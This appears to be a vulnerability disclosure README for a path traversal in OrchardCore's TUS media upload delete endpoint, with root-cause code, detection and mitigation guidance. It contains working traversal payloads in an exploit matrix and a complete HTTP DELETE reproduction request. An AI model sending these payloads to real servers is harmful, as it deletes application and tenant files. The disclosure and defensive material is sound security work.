<p align="center"><img src="assets/banner.svg" alt="OrchardCore TUS Path Traversal" width="100%"></p>

# OrchardCore — TUS Upload-ID Path Traversal (CVE pending)

**CVE:** requested via GitHub Security Advisory · *this title is updated the moment a CVE ID is assigned*  
**Severity:** High — [CVSS 3.1 7.1](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H) · AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H  
**CWE:** [CWE-22](https://cwe.mitre.org/data/definitions/22.html) path traversal → [CWE-73](https://cwe.mitre.org/data/definitions/73.html) arbitrary file delete  
**Platform:** Windows-hosted OrchardCore (confirmed) · Linux not exploitable via encoded separators (see matrix)  
**Auth:** authenticated user with `MediaPermissions.ManageMedia`  
**Status:** reported privately · coordinated disclosure

![severity](https://img.shields.io/badge/severity-high%207.1-red) ![cwe](https://img.shields.io/badge/CWE--22-path%20traversal-orange) ![platform](https://img.shields.io/badge/platform-Windows-blue) ![status](https://img.shields.io/badge/status-reported%20privately-yellow)

---

## TL;DR

`DELETE /api/media/tus/{fileId}` passes the raw route value into
`Path.Combine(tempRoot, fileId)`; tusdotnet's delete intent only checks that the
file exists and is not expired. An authenticated media manager can therefore
delete **any file the process can write** — app binaries, `web.config`,
`appsettings.json`, another tenant's `App_Data` — by sending `..\` segments
(or an absolute path) as the upload ID. No real upload is required.

## Affected versions

| Version | Status |
|---|---|
| v3.0.1 (2026-07-09) and earlier | **not affected** — TUS feature absent |
| main (since `0a12489`, 2026-08-04 "Media Gallery Vue 3" #14256) | **affected** |
| future 3.x builds from main | affected until fixed |

No stable release contains the vulnerable TUS storage yet; the finding affects
the current main branch and any build/deployment taken from it.

## Root cause

`src/OrchardCore.Modules/OrchardCore.Media/Services/DiskTusTempStore.cs`

```csharp
private string GetDataPath(string fileId) =>
    Path.Combine(_tempDirectory, fileId);   // fileId = raw route value
```

`DeleteFileHandler` requires only:

1. `FileExist` → `File.Exists(Path.Combine(tempRoot, fileId))`
2. `FileHasNotExpired` → missing cache key ⇒ treated as not expired

then `DeleteFileAsync(fileId)` → `TryDelete` → `File.Delete(...)`.

Default temp root: `%LOCALAPPDATA%\OrchardCore\Temp\<Tenant>\TusUploads`
(or `OrchardCore:TempDirectory:Path`).

## Exploit matrix (tested on Windows, net11.0, SQLite)

| Payload | Result | File deleted |
|---|---|---|
| unauthenticated `..\..\..\victim.txt` | 404 | no (auth required) |
| raw backslash `..\..\..\victim.txt` | **204** | **yes** |
| encoded `..%5C..%5C..%5Cvictim.txt` | **204** | **yes** |
| encoded `..%2F..%2F..%2Fvictim.txt` | 404 | no (not decoded) |
| absolute `C:\lab\abs-victim.txt` | **204** | **yes** |
| `HEAD` traversal (existence oracle) | **200** | — |

Evidence: `evidence/transcript.txt`, `evidence/advanced.txt`.

## Impact

An authenticated media manager can delete arbitrary files writable by the app:
application binaries, configuration, other tenants' `App_Data`, deployment
artefacts → persistent DoS, tenant-isolation loss, and potential host takeover
when executable configuration is writable (same boundary as
[GHSA-hfwg-3vv2-mprx](https://github.com/OrchardCMS/OrchardCore/security/advisories/GHSA-hfwg-3vv2-mprx)).

## Reproduction

```http
DELETE /api/media/tus/..\..\..\victim.txt HTTP/1.1
Host: 127.0.0.1:5099
Tus-Resumable: 1.0.0
Cookie: <session of a ManageMedia user>
```

```console
204 No Content        # victim file outside the temp root deleted
```

Automation: `poc/poc_f001.py` (env `F001_BASE`, `F001_LAB`).

## Detection

- IIS/Kestrel/WAF: `DELETE` to `/api/media/tus/*` whose path contains
  `..`, `%5C`, `%2f`, or a drive letter; 204 responses for such IDs.
- OrchardCore log: TUS delete of IDs that are not GUIDs (legit IDs are 32-char hex).
- EDR: `w3wp.exe`/`dotnet.exe` deleting files outside `App_Data`/`Media`.

## Mitigation

- Patch: validate/reject `fileId` (separators, rooted paths) and enforce
  containment after resolution (the `PathExtensions.IsOutsideOfBasePath` pattern
  from PR #20120). Apply to Azure/S3 TUS temp stores too.
- Interim: disable `OrchardCore.Media.Tus`, or restrict `ManageMedia` to trusted
  administrators; audit TUS DELETE logs.

## Timeline

| Date | Event |
|---|---|
| 2026-12-23 | Finding reproduced on main @ `382bc1c` (Windows lab) |
| 2026-12-23 | Private GitHub Security Advisory submitted to OrchardCore |
| — | CVE assignment / fix / coordinated public release |

## Credit

Research and PoC: **Parsa Mahmoudi**. Tested only in a local lab.

## License

MIT — see [LICENSE](LICENSE).
